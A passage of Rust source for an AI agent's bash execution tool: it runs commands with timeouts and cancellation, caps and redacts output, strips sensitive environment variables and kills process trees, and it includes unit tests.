    if let ExecTarget::Container { context, .. } = exec_target {
        context.mark_executed();
    }
    let mut child = match cmd.spawn() {
        Ok(child) => child,
        Err(e) => {
            aux.cleanup().await;
            if let Some(p) = proxy {
                p.shutdown().await;
            }
            let _ = std::fs::remove_file(&log_path);
            return Err(ToolError::new(format!("failed to start background shell: {e}")));
        }
    };
    let pid = child.id();
    // Background output is piped through a capped writer so a runaway command cannot fill
    // the disk: at most `BACKGROUND_OUTPUT_MAX_BYTES` is persisted, then a truncation notice
    // is appended and further output is discarded (still drained so the child never blocks).
    let stdout_pipe = child.stdout.take();
    let stderr_pipe = child.stderr.take();
    let truncated = Arc::new(AtomicBool::new(false));
    let mut writer_task = tokio::spawn(capture_background_output(
        log_file,
        stdout_pipe,
        stderr_pipe,
        BACKGROUND_OUTPUT_MAX_BYTES,
        Arc::clone(&truncated),
    ));
    let description = parsed
        .description
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
        .unwrap_or_else(|| collapsed_command_prefix(&parsed.command, 80));

    let cancel_flag = Arc::new(AtomicBool::new(false));
    let mut state = TaskState::new_bash(&task_id, &parsed.command, &cwd, description, &log_path);
    state.pid = pid;
    state.session_id = ctx.session_id.clone();
    state.project_id = ctx.project_id.clone();
    state.cancel_flag = Some(Arc::clone(&cancel_flag));
    tasks.register(state);
    tasks.set_status(&task_id, TaskStatus::Running);

    let monitor_id = task_id.clone();
    let monitor_log_path = log_path.clone();
    let monitor_tag = proc_tag.clone();
    let monitor_cancel = Arc::clone(&cancel_flag);
    tokio::spawn(async move {
        enum BgWait {
            Exited(std::io::Result<std::process::ExitStatus>),
            Cancelled,
        }
        let cancel_watcher = Arc::clone(&monitor_cancel);
        let waited = tokio::select! {
            biased;
            _ = crate::providers::llm::wait_for_cancel(cancel_watcher) => {
                kill_process_tree_tagged(&mut child, Some(&monitor_tag));
                aux.kill_inner().await;
                let _ = tokio::time::timeout(Duration::from_secs(5), child.wait()).await;
                BgWait::Cancelled
            }
            result = child.wait() => BgWait::Exited(result),
        };
        if monitor_cancel.load(Ordering::SeqCst) {
            // task_stop / stop endpoint may have killed only the shell's process group;
            // sweep every tagged descendant (including setsid children) and container exec.
            kill_tagged_processes(&monitor_tag);
            aux.kill_inner().await;
        }
        // Let the output pump drain and flush the log (bounded in case a detached child
        // still holds the inherited pipe open after the shell exits).
        if tokio::time::timeout(Duration::from_secs(3), &mut writer_task).await.is_err() {
            writer_task.abort();
        }
        // Keep the per-command capture proxy alive until the command finishes, then wait for
        // in-flight captures to land before marking the task terminal.
        if let Some(p) = proxy {
            p.shutdown().await;
        }
        aux.cleanup().await;
        let mut summary = read_log_tail(&monitor_log_path, 4096);
        if truncated.load(Ordering::SeqCst) && !summary.contains("truncated") {
            summary.push_str(" [output truncated at the 50 MB limit]");
        }
        if matches!(waited, BgWait::Cancelled) || monitor_cancel.load(Ordering::SeqCst) {
            // Already (or being) stopped via task_stop / stop endpoint: make sure status is
            // Killed without overriding an explicit stop into a failure or completion.
            tasks.kill(&monitor_id);
            return;
        }
        match waited {
            BgWait::Exited(Ok(status)) if status.success() => {
                let code = status.code();
                tasks.update(&monitor_id, move |t| t.exit_code = code);
                tasks.complete(&monitor_id, summary);
            }
            BgWait::Exited(Ok(status)) => {
                let code = status.code();
                let label = code.map(|c| c.to_string()).unwrap_or_else(|| "signal".to_string());
                tasks.update(&monitor_id, move |t| t.exit_code = code);
                tasks.fail(&monitor_id, format!("exit code {label}: {summary}"));
            }
            BgWait::Exited(Err(err)) => {
                tasks.fail(&monitor_id, format!("failed to wait for process: {err}"));
            }
            BgWait::Cancelled => {
                tasks.kill(&monitor_id);
            }
        }
    });

    // Keep the summary prefix clean and stable: `bash <cmd first 60 chars> (background)`.
    let summary = format!("bash {} (background)", collapsed_command_prefix(&parsed.command, 60));
    let pid_text = pid.map(|p| p.to_string()).unwrap_or_else(|| "unknown".to_string());
    let content = format!(
        "Background command started.\n\
         task_id: {task_id}\n\
         pid: {pid_text}\n\
         log_file: {}\n\
         Output is capped at 50 MB; if the limit is reached, further output is discarded and the log ends with a truncation notice (the full output is truncated).\n\
         Use task_output with task_id=\"{task_id}\" and offset=0 to read incremental output; task_stop to stop the process tree.",
        log_path.display()
    );
    Ok(ToolResult::ok(content).with_summary(summary))
}

/// Format the size cap for the truncation notice (`50 MB` for the default cap).
fn background_limit_label(max_bytes: u64) -> String {
    if max_bytes == 50 * 1024 * 1024 {
        "50 MB".to_string()
    } else {
        format!("{max_bytes} bytes")
    }
}

async fn pump_output_reader<R: AsyncRead + Unpin>(
    mut reader: R,
    tx: tokio::sync::mpsc::Sender<Vec<u8>>,
) {
    let mut buf = vec![0u8; BACKGROUND_OUTPUT_CHUNK_BYTES];
    loop {
        match reader.read(&mut buf).await {
            Ok(0) => break,
            Ok(n) => {
                if tx.send(buf[..n].to_vec()).await.is_err() {
                    break;
                }
            }
            Err(err) if err.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(_) => break,
        }
    }
}

/// Read a background child's stdout/stderr pipes and write at most `max_bytes` to `file`.
/// When the cap is reached one truncation-notice line is appended and the rest of the
/// output is drained and discarded; `truncated` is set in that case.
async fn capture_background_output(
    file: std::fs::File,
    stdout: Option<ChildStdout>,
    stderr: Option<ChildStderr>,
    max_bytes: u64,
    truncated: Arc<AtomicBool>,
) -> std::io::Result<()> {
    let (tx, rx) = tokio::sync::mpsc::channel::<Vec<u8>>(32);
    let out_task = stdout.map(|mut reader| {
        let tx = tx.clone();
        tokio::spawn(async move { pump_output_reader(&mut reader, tx).await })
    });
    let err_task = stderr.map(|mut reader| {
        let tx = tx.clone();
        tokio::spawn(async move { pump_output_reader(&mut reader, tx).await })
    });
    drop(tx);
    let result = write_capped_output(file, rx, max_bytes, truncated).await;
    if let Some(task) = out_task {
        let _ = task.await;
    }
    if let Some(task) = err_task {
        let _ = task.await;
    }
    result
}

/// Write chunks from `rx` to `file` up to `max_bytes`, appending a single truncation notice
/// once the limit is reached and discarding everything after it. Each write is flushed so
/// incremental `task_output` readers see progress while the command is still running.
async fn write_capped_output(
    file: std::fs::File,
    mut rx: tokio::sync::mpsc::Receiver<Vec<u8>>,
    max_bytes: u64,
    truncated: Arc<AtomicBool>,
) -> std::io::Result<()> {
    let mut file = tokio::fs::File::from_std(file);
    let mut written: u64 = 0;
    let mut capped = false;
    let mut last_was_newline = true;
    let limit_label = background_limit_label(max_bytes);
    while let Some(mut chunk) = rx.recv().await {
        if chunk.is_empty() || capped {
            continue;
        }
        // Redact credentials in the internal task log returned by `task_output`.
        let redacted = crate::logs::redact_text(&String::from_utf8_lossy(&chunk));
        chunk = redacted.into_bytes();
        if chunk.is_empty() {
            continue;
        }
        let remaining = max_bytes.saturating_sub(written);
        if chunk.len() as u64 >= remaining {
            let take = remaining as usize;
            if take > 0 {
                file.write_all(&chunk[..take]).await?;
                written += take as u64;
                last_was_newline = chunk[take - 1] == b'\n';
            }
            let leading_newline = if written > 0 && !last_was_newline { "\n" } else { "" };
            let notice = format!(
                "{leading_newline}[bash output truncated: reached the {limit_label} limit; further output was discarded]\n"
            );
            file.write_all(notice.as_bytes()).await?;
            file.flush().await?;
            capped = true;
            truncated.store(true, Ordering::SeqCst);
        } else {
            file.write_all(&chunk).await?;
            file.flush().await?;
            written += chunk.len() as u64;
            last_was_newline = chunk.last() == Some(&b'\n');
        }
    }
    file.flush().await?;
    Ok(())
}

/// Collapse whitespace in `command` and take at most `max_chars` characters.
fn collapsed_command_prefix(command: &str, max_chars: usize) -> String {
    let collapsed = command.split_whitespace().collect::<Vec<_>>().join(" ");
    collapsed.chars().take(max_chars).collect()
}

/// Read the last `max_bytes` bytes of a log file as lossy UTF-8 (summary for notifications).
fn read_log_tail(path: &Path, max_bytes: u64) -> String {
    let Ok(mut file) = std::fs::File::open(path) else { return String::new() };
    let len = file.metadata().map(|m| m.len()).unwrap_or(0);
    let start = len.saturating_sub(max_bytes);
    if file.seek(SeekFrom::Start(start)).is_err() {
        return String::new();
    }
    let mut buf = Vec::new();
    if file.read_to_end(&mut buf).is_err() {
        return String::new();
    }
    crate::logs::redact_text(String::from_utf8_lossy(&buf).trim())
}

/// Outcome of one shell invocation.
#[derive(Debug, Clone)]
struct BashRun {
    /// Text returned to the model: (possibly truncated) output plus status footer.
    content: String,
    /// e.g. `exit 0, 0.02s` or `killed after 0.3s timeout` (without brackets).
    status_label: String,
    is_error: bool,
}

/// Run `command` in `cwd` with a timeout; never returns `Err` for command failures
/// (non-zero exit / timeout / cancellation are reported in the result), only for
/// infrastructure errors such as being unable to create the output file or spawn the shell.
///
/// When `cancel` is set, the wait races the cancel flag: setting it kills the whole process
/// group and returns a cancelled result promptly (used by `task_stop` / session interruption).
async fn run_bash(
    command: &str,
    cwd: &Path,
    timeout_ms: u64,
    output_dir: &Path,
    max_result_chars: usize,
    cancel: Option<Arc<AtomicBool>>,
    proxy: Option<TrafficProxy>,
    exec_target: &ExecTarget,
) -> Result<BashRun, ToolError> {
    tokio::fs::create_dir_all(output_dir).await.map_err(|e| {
        ToolError::new(format!("failed to create tool output dir {}: {e}", output_dir.display()))
    })?;
    let output_path = output_dir.join(format!("{}.txt", Uuid::new_v4()));
    let out_file = std::fs::File::create(&output_path).map_err(|e| {
        ToolError::new(format!("failed to create output file {}: {e}", output_path.display()))
    })?;

    // The per-command capture/scope proxy was already started by `call()` (before the scope
    // pre-check, so the checker knows the injected loopback port); it is injected into this
    // child only and shut down below when the command finishes.
    let proc_tag = Uuid::new_v4().simple().to_string();
    let aux = ContainerAux::start(exec_target, proxy.as_ref()).await;
    let mut cmd = match build_command(
        command,
        cwd,
        Some(&out_file),
        proxy.as_ref(),
        exec_target,
        aux.proxy_env().as_deref(),
        Some(&proc_tag),
    ) {
        Ok(cmd) => cmd,
        Err(err) => {
            aux.cleanup().await;
            if let Some(p) = proxy {
                p.shutdown().await;
            }
            return Err(err);
        }
    };
    if let ExecTarget::Container { context, .. } = exec_target {
        context.mark_executed();
    }
    let started = Instant::now();
    let mut child = match cmd.spawn() {
        Ok(child) => child,
        Err(e) => {
            aux.cleanup().await;
            if let Some(p) = proxy {
                p.shutdown().await;
            }
            return Err(ToolError::new(format!("failed to start shell: {e}")));
        }
    };
    // The child owns duplicated descriptors; drop the parent's copy.
    drop(out_file);

    enum WaitOutcome {
        Finished(std::io::Result<std::process::ExitStatus>),
        TimedOut,
        Cancelled,
    }
    let outcome = match cancel {
        Some(flag) => {
            tokio::select! {
                biased;
                _ = crate::providers::llm::wait_for_cancel(flag) => WaitOutcome::Cancelled,
                waited = tokio::time::timeout(Duration::from_millis(timeout_ms), child.wait()) => {
                    match waited {
                        Ok(result) => WaitOutcome::Finished(result),
                        Err(_) => WaitOutcome::TimedOut,
                    }
                }
            }
        }
        None => match tokio::time::timeout(Duration::from_millis(timeout_ms), child.wait()).await {
            Ok(result) => WaitOutcome::Finished(result),
            Err(_) => WaitOutcome::TimedOut,
        },
    };
    let outcome_result: Result<(String, bool), ToolError> = match outcome {
        WaitOutcome::Finished(Ok(status)) => {
            let secs = started.elapsed().as_secs_f64();
            Ok(match status.code() {
                Some(0) => (format!("exit 0, {secs:.1}s"), false),
                Some(code) => (format!("exit {code}, {secs:.1}s"), true),
                None => (format!("killed by signal, {secs:.1}s"), true),
            })
        }
        WaitOutcome::Finished(Err(e)) => Err(ToolError::new(format!("failed to wait for command: {e}"))),
        WaitOutcome::TimedOut => {
            kill_process_tree_tagged(&mut child, Some(&proc_tag));
            kill_container_target(exec_target).await;
            // Reap the killed child, bounded so a stuck process cannot hang the agent.
            let _ = tokio::time::timeout(Duration::from_secs(5), child.wait()).await;
            Ok((format!("killed after {}s timeout", format_timeout_secs(timeout_ms)), true))
        }
        WaitOutcome::Cancelled => {
            kill_process_tree_tagged(&mut child, Some(&proc_tag));
            kill_container_target(exec_target).await;
            let _ = tokio::time::timeout(Duration::from_secs(5), child.wait()).await;
            let secs = started.elapsed().as_secs_f64();
            Ok((format!("cancelled after {secs:.1}s"), true))
        }
    };
    // Stop the proxy and wait for in-flight captures (the command has finished).
    if let Some(p) = proxy {
        p.shutdown().await;
    }
    aux.cleanup().await;
    let (status_label, is_error) = outcome_result?;

    let raw = read_output_file(&output_path);
    // Redact credentials/secrets in the text returned to the model; the persisted output
    // file on disk is left untouched (it may be a file the command itself produced).
    let body = crate::logs::redact_text(&truncate_middle(&raw, max_result_chars, &output_path));

    let mut content = body;
    if !content.is_empty() && !content.ends_with('\n') {
        content.push('\n');
    }
    content.push('[');
    content.push_str(&status_label);
    content.push_str("]\n");

    Ok(BashRun { content, status_label, is_error })
}

/// Build the platform shell command with stdio wired to the shared output file.
fn build_command(
    command: &str,
    cwd: &Path,
    out_file: Option<&std::fs::File>,
    proxy: Option<&TrafficProxy>,
    exec_target: &ExecTarget,
    container_proxy: Option<&[(String, String)]>,
    proc_tag: Option<&str>,
) -> Result<Command, ToolError> {
    let mut cmd = match exec_target {
        ExecTarget::Host => {
            #[cfg(unix)]
            let cmd = {
                let mut cmd = Command::new("bash");
                cmd.arg("-lc").arg(command);
                // Own process group led by the shell so a timeout can kill the whole tree.
                cmd.process_group(0);
                cmd
            };
            #[cfg(windows)]
            let cmd = {
                let mut cmd = Command::new("cmd");
                cmd.arg("/C").arg(command);
                cmd
            };
            cmd
        }
        ExecTarget::Container { context, token } => {
            let mut cmd = Command::new(context.docker_program());
            cmd.arg("exec").arg("-w").arg("/workspace");
            cmd.arg("-e").arg(format!("OXSY_EXEC_TOKEN={token}"));
            if let Some(pairs) = container_proxy {
                for (key, value) in pairs {
                    cmd.arg("-e").arg(format!("{key}={value}"));
                }
            }
            cmd.arg(&context.container_name);
            let shell = context.exec_shell_args();
            if shell.is_empty() {
                cmd.arg("bash").arg("-lc");
            } else {
                for arg in &shell {
                    cmd.arg(arg);
                }
            }
            cmd.arg(command);
            #[cfg(unix)]
            cmd.process_group(0);
            cmd
        }
    };

    cmd.current_dir(cwd).stdin(Stdio::null());
    match out_file {
        Some(out_file) => {
            let stdout = out_file
                .try_clone()
                .map_err(|e| ToolError::new(format!("failed to clone output handle: {e}")))?;
            let stderr = out_file
                .try_clone()
                .map_err(|e| ToolError::new(format!("failed to clone output handle: {e}")))?;
            cmd.stdout(Stdio::from(stdout)).stderr(Stdio::from(stderr));
        }
        // Background tasks are piped so `capture_background_output` can enforce the log cap.
        None => {
            cmd.stdout(Stdio::piped()).stderr(Stdio::piped());
        }
    }
    // Same environment policy on Unix and Windows (design doc §5.8).
    apply_env_filter(&mut cmd);
    // Per-command capture proxy env vars are injected after the env filter (never stripped).
    if matches!(exec_target, ExecTarget::Host)
        && let Some(proxy) = proxy
    {
        apply_proxy_env(&mut cmd, proxy);
    }
    // Tag every host process spawned by this command so timeout/cancel can kill `setsid`
    // and reparented descendants that escaped the process group.
    if matches!(exec_target, ExecTarget::Host)
        && let Some(tag) = proc_tag
    {
        cmd.env(PROC_TAG_ENV, tag);
    }
    Ok(cmd)
}

/// Whether an environment variable name looks sensitive (case-insensitive). Matches names
/// containing `KEY`, `SECRET`, `TOKEN`, `PASSWORD`, `PASSWD`, `CREDENTIAL`, `AUTH`,
/// `COOKIE`, `SESSION`, `DATABASE_URL`, `REDIS_URL` or `CONNECTION_STRING`, names ending in
/// `_PWD` / `_DSN` (e.g. `MYSQL_PWD`), and exact connection/proxy variables such as `DSN`
/// or `MONGO_URL`. `PATH`, `HOME`, `PWD`, `OXSY_MODEL` and `ANTHROPIC_BASE_URL` are kept.
pub fn is_sensitive_env_var(name: &str) -> bool {
    let upper = name.to_ascii_uppercase();
    if SENSITIVE_ENV_MARKERS.iter().any(|marker| upper.contains(marker)) {
        return true;
    }
    if SENSITIVE_ENV_SUFFIXES.iter().any(|suffix| upper.ends_with(suffix)) {
        return true;
    }
    SENSITIVE_ENV_EXACT.iter().any(|exact| upper == *exact)
}

/// Whether a value of `OXSY_BASH_KEEP_ENV` disables the environment filter (only `1` does).
pub fn keep_env_requested(value: Option<&str>) -> bool {
    matches!(value.map(str::trim), Some("1"))
}

fn bash_keep_env() -> bool {
    let value = std::env::var(KEEP_ENV_VAR).ok();
    keep_env_requested(value.as_deref())
}

/// Configure the child process environment. By default the child gets a clean environment
/// (parent environment minus sensitive variables); with `OXSY_BASH_KEEP_ENV=1` the child
/// simply inherits the parent environment unchanged. Shared with skill shell embedding.
pub(crate) fn apply_env_filter(cmd: &mut Command) {
    if bash_keep_env() {
        return;
    }
    cmd.env_clear();
    for (name, value) in std::env::vars_os() {
        if name.to_str().is_some_and(is_sensitive_env_var) {
            continue;
        }
        cmd.env(name, value);
    }
}

/// Kill the child and every process it spawned. Shared with the hooks runner.
#[cfg(unix)]
pub(crate) fn kill_process_tree(child: &mut tokio::process::Child) {
    kill_process_tree_tagged(child, None);
}

#[cfg(unix)]
fn kill_process_tree_tagged(child: &mut tokio::process::Child, tag: Option<&str>) {
    if let Some(pid) = child.id() {
        // The child called `process_group(0)`, so its process group id equals its pid.
        let pgid = nix::unistd::Pid::from_raw(pid as i32);
        let _ = nix::sys::signal::killpg(pgid, nix::sys::signal::Signal::SIGKILL);
    }
    // Fallback in case the process group is already gone or killpg failed.
    let _ = child.start_kill();
    if let Some(tag) = tag {
        kill_tagged_processes(tag);
    }
}

/// SIGKILL every process whose environment carries our per-command tag. Works across
/// `setsid` / double-fork / reparented descendants on Linux via `/proc/<pid>/environ`.
#[cfg(target_os = "linux")]
fn kill_tagged_processes(tag: &str) {
    use nix::sys::signal::{Signal, kill};
    use nix::unistd::Pid;
    if tag.is_empty() {
        return;
    }
    let needle = format!("{}={tag}", PROC_TAG_ENV);
    for _ in 0..3 {
        let Ok(entries) = std::fs::read_dir("/proc") else { return };
        let mut found = false;
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Some(pid_str) = name.to_str() else { continue };
            let Ok(pid) = pid_str.parse::<i32>() else { continue };
            if pid <= 1 || pid == std::process::id() as i32 {
                continue;
            }
            let Ok(environ) = std::fs::read(entry.path().join("environ")) else { continue };
            if environ
                .split(|b| *b == 0)
                .any(|entry| entry == needle.as_bytes())
            {
                let _ = kill(Pid::from_raw(pid), Signal::SIGKILL);
                found = true;
            }
        }
        if !found {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
}

#[cfg(all(unix, not(target_os = "linux")))]
fn kill_tagged_processes(tag: &str) {
    let _ = tag;
}

#[cfg(windows)]
pub(crate) fn kill_process_tree(child: &mut tokio::process::Child) {
    kill_process_tree_tagged(child, None);
}

#[cfg(windows)]
fn kill_process_tree_tagged(child: &mut tokio::process::Child, _tag: Option<&str>) {
    if let Some(pid) = child.id() {
        let _ = std::process::Command::new("taskkill")
            .args(["/PID", &pid.to_string(), "/T", "/F"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
    }
    let _ = child.start_kill();
}

#[cfg(windows)]
fn kill_tagged_processes(_tag: &str) {}

/// Format a timeout in milliseconds as a short seconds string: `120` → `120`, `300` → `0.3`.
fn format_timeout_secs(ms: u64) -> String {
    if ms % 1_000 == 0 {
        (ms / 1_000).to_string()
    } else if ms % 100 == 0 {
        format!("{:.1}", ms as f64 / 1_000.0)
    } else {
        format!("{:.2}", ms as f64 / 1_000.0)
    }
}

/// Read the persisted output. Files larger than `MAX_FULL_READ_BYTES` are read as head and
/// tail chunks only, so a runaway command cannot exhaust memory.
fn read_output_file(path: &Path) -> String {
    let len = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    if len <= MAX_FULL_READ_BYTES {
        return std::fs::read(path)
            .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
            .unwrap_or_default();
    }

    let mut file = match std::fs::File::open(path) {
        Ok(file) => file,
        Err(_) => return String::new(),
    };
    let mut head = vec![0u8; EDGE_READ_BYTES as usize];
    let head_read = file.read(&mut head).unwrap_or(0);
    head.truncate(head_read);

    let tail_start = len.saturating_sub(EDGE_READ_BYTES);
    let mut tail = Vec::with_capacity(EDGE_READ_BYTES as usize);
    if file.seek(SeekFrom::Start(tail_start)).is_ok() && file.read_to_end(&mut tail).is_ok() {
        if tail.len() as u64 > EDGE_READ_BYTES {
            let cut = tail.len() - EDGE_READ_BYTES as usize;
            tail.drain(..cut);
        }
    }

    let head = String::from_utf8_lossy(&head).into_owned();
    let tail = String::from_utf8_lossy(&tail).into_owned();
    format!(
        "{head}\n…[preview truncated: file is {len} bytes; full output: {}]…\n{tail}",
        path.display()
    )
}

/// Keep the head and tail of `text` when it has more than `max_chars` characters, inserting
/// `\n…[N chars truncated; full output: <path>]…\n` in the middle. `max_chars == 0` disables
/// truncation.
pub fn truncate_middle(text: &str, max_chars: usize, full_path: &Path) -> String {
    if max_chars == 0 {
        return text.to_string();
    }
    let total = text.chars().count();
    if total <= max_chars {
        return text.to_string();
    }
    let head_len = max_chars / 2;
    let tail_len = max_chars - head_len;
    let omitted = total - head_len - tail_len;

    let mut out = String::new();
    out.extend(text.chars().take(head_len));
    out.push_str(&format!(
        "\n…[{omitted} chars truncated; full output: {}]…\n",
        full_path.display()
    ));
    out.extend(text.chars().skip(total - tail_len));
    out
}

/// Collapse whitespace/newlines in a command to a single line and shorten it for display.
fn summarize_command(command: &str) -> String {
    let collapsed: String = command.split_whitespace().collect::<Vec<_>>().join(" ");
    if collapsed.chars().count() <= SUMMARY_COMMAND_MAX_CHARS {
        return collapsed;
    }
    let mut short: String = collapsed.chars().take(SUMMARY_COMMAND_MAX_CHARS - 1).collect();
    short.push('…');
    short
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;
    use std::path::PathBuf;

    struct TestDir(PathBuf);

    impl TestDir {
        fn new() -> Self {
            let dir = std::env::temp_dir().join(format!("oxsy-bash-test-{}", Uuid::new_v4()));
            std::fs::create_dir_all(&dir).unwrap();
            Self(dir)
        }
        fn path(&self) -> &Path {
            &self.0
        }
        fn ctx(&self, timeout_ms: u64, max_chars: usize) -> ToolContext {
            ToolContext {
                caller_id: None,
                session_id: None,
                project_id: None,
                cwd: self.0.clone(),
                bash_timeout_ms: timeout_ms,
                max_result_size_chars: max_chars,
                tool_output_dir: self.0.join("tool-output"),
                parent_agent: None,
                parent_tool_use_id: None,
                subagent_event_tx: None,
                skills: None,
                tasks: None,
                tools: None,
                traffic: None,
            }
        }
    }

    impl Drop for TestDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn foreground_bash_is_interrupted_by_the_cancel_flag() {
        use crate::agents::runtime::ParentAgentState;
        let dir = TestDir::new();
        let flag = Arc::new(AtomicBool::new(false));
        let provider: Arc<dyn crate::providers::LlmProvider> =
            Arc::new(crate::agents::testing::ScriptedProvider::new(Vec::new()));
        let mut parent = crate::agents::testing::parent_context(
            provider,
            crate::tools::registry::ToolRegistry::new(),
            dir.path(),
            crate::agents::registry::AgentRegistry::with_user_dir(dir.path(), None),
        );
        parent.cancel_flag = Some(Arc::clone(&flag));
        let mut ctx = dir.ctx(30_000, 30_000);
        ctx.parent_agent = Some(Arc::new(ParentAgentState::from_context(&parent)));

        let trigger = Arc::clone(&flag);
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(150)).await;
            trigger.store(true, Ordering::SeqCst);
        });
        let started = Instant::now();
        let result = BashTool::new()
            .call(json!({"command": "sleep 10"}), &ctx)
            .await
            .expect("cancelled bash returns a result, not an infrastructure error");
        assert!(started.elapsed() < Duration::from_secs(3), "cancel must interrupt promptly");
        assert!(result.is_error);
        assert!(result.content.contains("[cancelled after "), "content: {}", result.content);
        let summary = result.summary.unwrap_or_default();
        assert!(summary.contains("cancelled after "), "summary: {summary}");
    }

    #[tokio::test]
    async fn echo_returns_output_exit_zero_and_persists_file() {
        let dir = TestDir::new();
        let ctx = dir.ctx(5_000, 30_000);
        let result = BashTool::new()
            .call(json!({"command": "echo hello-0xsy"}), &ctx)
            .await
            .unwrap();

        assert!(!result.is_error);
        assert!(result.content.contains("hello-0xsy"), "content: {}", result.content);
        assert!(result.content.starts_with("hello-0xsy\n"), "content: {}", result.content);
        assert!(result.content.trim_end().ends_with("s]"), "content: {}", result.content);
        assert!(result.content.contains("[exit 0, "), "content: {}", result.content);
        let summary = result.summary.expect("bash results carry a summary");
        assert!(summary.starts_with("echo hello-0xsy → exit 0, "), "summary: {summary}");

        let files: Vec<_> = std::fs::read_dir(dir.path().join("tool-output"))
            .unwrap()
            .map(|e| e.unwrap().path())
            .collect();
        assert_eq!(files.len(), 1);
        assert!(files[0].extension().is_some_and(|e| e == "txt"));
        let raw = std::fs::read_to_string(&files[0]).unwrap();
        assert_eq!(raw, "hello-0xsy\n");
    }

    #[tokio::test]
    async fn nonzero_exit_is_an_error_with_status_footer() {
        let dir = TestDir::new();
        let ctx = dir.ctx(5_000, 30_000);
        let result = BashTool::new()
            .call(json!({"command": "echo oops; exit 3"}), &ctx)
            .await
            .unwrap();
        assert!(result.is_error);
        assert!(result.content.contains("oops"));
        assert!(result.content.contains("[exit 3, "), "content: {}", result.content);
        assert!(result.summary.unwrap().contains("exit 3"));
    }

    #[tokio::test]
    async fn stderr_is_merged_into_output() {
        let dir = TestDir::new();
        let ctx = dir.ctx(5_000, 30_000);
        let result = BashTool::new()
            .call(json!({"command": "echo out-line; echo err-line >&2"}), &ctx)
            .await
            .unwrap();
        assert!(result.content.contains("out-line"));
        assert!(result.content.contains("err-line"));
        assert!(!result.is_error);
    }

    #[tokio::test]
    async fn timeout_kills_whole_process_group_quickly() {
        let dir = TestDir::new();
        let marker = dir.path().join("leaked.txt");
        // The background subshell would write `marker` after 1s if it survived the kill.
        let command = format!("(sleep 1; echo leaked > '{}') & sleep 5", marker.display());
        let ctx = dir.ctx(300, 30_000);

        let started = Instant::now();
        let result = BashTool::new()
            .call(json!({"command": command}), &ctx)
            .await
            .unwrap();
        let elapsed = started.elapsed();

        assert!(elapsed < Duration::from_secs(2), "timeout took too long: {elapsed:?}");
        assert!(result.is_error);
        assert!(
            result.content.contains("[killed after 0.3s timeout]"),
            "content: {}",
            result.content
        );
        assert!(result.summary.unwrap().contains("killed after 0.3s timeout"));

        // Wait past the point where the orphaned subshell would have written the marker.
        tokio::time::sleep(Duration::from_millis(1_300)).await;
        assert!(!marker.exists(), "background process survived the process-group kill");
    }

    #[tokio::test]
    async fn model_timeout_is_clamped_to_minimum() {
        let dir = TestDir::new();
        let ctx = dir.ctx(5_000, 30_000);
        // timeout_ms below 1000 ms is clamped up to 1000 ms, so `sleep 0.2` still finishes.
        let result = BashTool::new()
            .call(json!({"command": "sleep 0.2; echo done", "timeout_ms": 1}), &ctx)
            .await
            .unwrap();
        assert!(!result.is_error, "content: {}", result.content);
        assert!(result.content.contains("done"));
    }

    #[tokio::test]
    async fn long_output_is_truncated_in_the_middle_with_marker() {
        let dir = TestDir::new();
        let ctx = dir.ctx(10_000, 200);
        let result = BashTool::new()
            .call(json!({"command": "seq 1 5000"}), &ctx)
            .await
            .unwrap();

        assert!(!result.is_error);
        assert!(result.content.contains("chars truncated; full output: "), "content: {}", result.content);
        let out_dir = dir.path().join("tool-output");
        assert!(
            result.content.contains(&out_dir.display().to_string()),
            "marker should point into {}: {}",
            out_dir.display(),
            result.content
        );
        // The status footer is appended after the truncated body and stays visible.
        assert!(result.content.trim_end().ends_with("s]"));
        assert!(result.content.contains("[exit 0, "));
        // Head keeps the beginning and tail keeps the end of the command output.
        assert!(result.content.starts_with("1\n2\n3\n"), "content: {}", result.content);
        assert!(result.content.contains("\n5000\n[exit 0, "), "content: {}", result.content);
    }

    #[test]
    fn truncate_middle_keeps_head_tail_and_reports_exact_count() {
        // 100 chars: a b c ... (repeating alphabet)
        let text: String = (0..100).map(|i| char::from(b'a' + (i % 26) as u8)).collect();
        let head: String = text.chars().take(10).collect();
        let tail: String = text.chars().skip(90).collect();
        let out = truncate_middle(&text, 20, Path::new("/tmp/full.txt"));
        assert_eq!(
            out,
            format!("{head}\n…[80 chars truncated; full output: /tmp/full.txt]…\n{tail}")
        );
    }

    #[test]
    fn truncate_middle_is_char_based_and_noop_when_fits() {
        let text = "中".repeat(30);
        let out = truncate_middle(&text, 10, Path::new("/tmp/中.txt"));
        assert!(out.starts_with(&"中".repeat(5)));
        assert!(out.ends_with(&"中".repeat(5)));
        assert!(out.contains("…[20 chars truncated; full output: /tmp/中.txt]…"));

        assert_eq!(truncate_middle("short", 20, Path::new("/tmp/x")), "short");
        assert_eq!(truncate_middle("short", 5, Path::new("/tmp/x")), "short");
        // 0 disables truncation.
        assert_eq!(truncate_middle(&text, 0, Path::new("/tmp/x")), text);
    }

    #[test]
    fn timeout_seconds_are_formatted_compactly() {
        assert_eq!(format_timeout_secs(120_000), "120");
        assert_eq!(format_timeout_secs(300), "0.3");
        assert_eq!(format_timeout_secs(1_500), "1.5");
        assert_eq!(format_timeout_secs(250), "0.25");
    }

    #[test]
    fn command_summary_collapses_whitespace_and_shortens() {
        assert_eq!(summarize_command("echo   hi\n  there"), "echo hi there");
        let long = "x".repeat(200);
        let short = summarize_command(&long);
        assert_eq!(short.chars().count(), SUMMARY_COMMAND_MAX_CHARS);
        assert!(short.ends_with('…'));
    }

    #[test]
    fn schema_exposes_expected_fields() {
        let schema = BashTool::new().input_schema();
        let json = serde_json::to_string(&schema).unwrap();
        assert!(schema["properties"]["command"].is_object(), "{json}");
        assert!(schema["properties"]["timeout_ms"].is_object(), "{json}");
        assert!(schema["properties"]["description"].is_object(), "{json}");
        assert!(schema["properties"]["run_in_background"].is_object(), "{json}");
        assert_eq!(schema["required"], json!(["command"]), "{json}");
        assert!(schema.get("$schema").is_none(), "{json}");
        assert!(schema.get("title").is_none(), "{json}");
    }

